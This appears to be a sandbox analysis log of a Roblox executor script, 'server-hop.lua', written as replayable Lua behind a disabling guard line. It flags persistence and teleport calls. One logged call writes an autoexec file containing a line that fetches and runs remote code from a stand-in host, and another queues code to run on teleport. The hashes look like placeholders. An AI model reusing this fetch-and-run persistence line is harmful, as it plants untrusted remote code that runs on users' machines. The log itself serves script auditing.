-- Rove env log: server-hop.lua, sandbox, offline, network off (answered 200), 2026-12-29 05:00 UTC
do return end -- Rove: this file is a log; delete this line to run it
-- Script server-hop.lua: 2.0 KB, sha256 ab12cd34ef56. 7 events, 1 thread, 3.2 s, ended: script finished.
-- Flags: !! persistence x3 (Stays after you leave), !! teleport x1 (Teleports you)
-- Read it top to bottom: each statement is something the script did, in order. "L12" is the line in the script, "!!" marks what to check, and remote code and bodies show as size + sha256.
-- Replaying it (delete the guard line) makes the logged calls again, in this order. It cannot reproduce what the log did not see: work inside functions that made no logged call, values computed between calls, and remote or obfuscated code (only its size and sha256); a function's body shows its logged runs where it was handed over.

-- L1 env; reads getgenv().HopLoaded --> nil
getgenv().HopLoaded = true -- L2 !! persistence, env
getgenv().Settings = {1, 2, minPlayers = 5, ["2nd key"] = "x"} -- L3
writefile("autoexec/hop.lua", "loadstring(game:HttpGet('https://x/hop'))()") -- L5 !! persistence, !! file write; write autoexec/hop.lua, 44 B sha256:c0ffee
local source = "<rove:code 64 B sha256:deadbeef from a string in the script>" -- not dumped: remote or protected code is shown as size + sha256
queueonteleport(source) -- L6 !! persistence
local TeleportService = game:GetService("TeleportService") -- L7
TeleportService:TeleportToPlaceInstance(606849621, "8f1c-job", game:GetService("Players").LocalPlayer) -- L8 !! teleport; teleport to 606849621 job 8f1c-job, not performed

-- ===== summary =====
-- End of log: script finished after 3.2 s.
